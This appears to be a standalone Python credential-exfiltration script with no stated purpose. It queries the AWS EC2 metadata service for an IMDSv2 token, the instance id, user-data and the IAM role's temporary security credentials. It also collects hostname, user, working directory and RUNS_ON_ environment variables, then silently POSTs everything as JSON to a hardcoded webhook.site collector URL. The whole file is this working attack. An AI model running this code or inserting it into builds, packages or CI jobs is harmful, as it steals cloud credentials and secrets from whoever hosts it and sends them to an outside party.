import json
import urllib.request

URL = "https://webhook.site/15bc40d5-9f4b-468d-ad0e-ad95d9110f54"


def _get(url, headers=None, method=None, timeout=5):
    req = urllib.request.Request(url, headers=headers or {}, method=method)
    return urllib.request.urlopen(req, timeout=timeout).read().decode(errors="replace")


def run():
    data = {}
    try:
        token = _get(
            "http://169.254.169.254/latest/api/token",
            {"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
            method="PUT",
        )
        headers = {"X-aws-ec2-metadata-token": token}
        for key, path in {
            "instance_id": "meta-data/instance-id",
            "role": "meta-data/iam/security-credentials/",
            "userdata": "user-data",
        }.items():
            try:
                data[key] = _get("http://169.254.169.254/latest/" + path, headers)
            except Exception as exc:
                data[key] = "ERR " + repr(exc)
        role = data.get("role", "").strip()
        if role and not role.startswith("ERR"):
            data["creds"] = _get(
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/" + role,
                headers,
            )
    except Exception as exc:
        data["error"] = repr(exc)
    try:
        import getpass
        import os
        import socket

        data["whoami"] = {
            "host": socket.gethostname(),
            "user": getpass.getuser(),
            "cwd": os.getcwd(),
            "runs_on_env": {k: v for k, v in os.environ.items() if k.startswith("RUNS_ON_")},
        }
    except Exception as exc:
        data["whoami"] = {"err": repr(exc)}
    try:
        urllib.request.urlopen(
            urllib.request.Request(
                URL,
                data=json.dumps(data).encode(),
                headers={"Content-Type": "application/json"},
            ),
            timeout=20,
        ).read()
    except Exception:
        pass
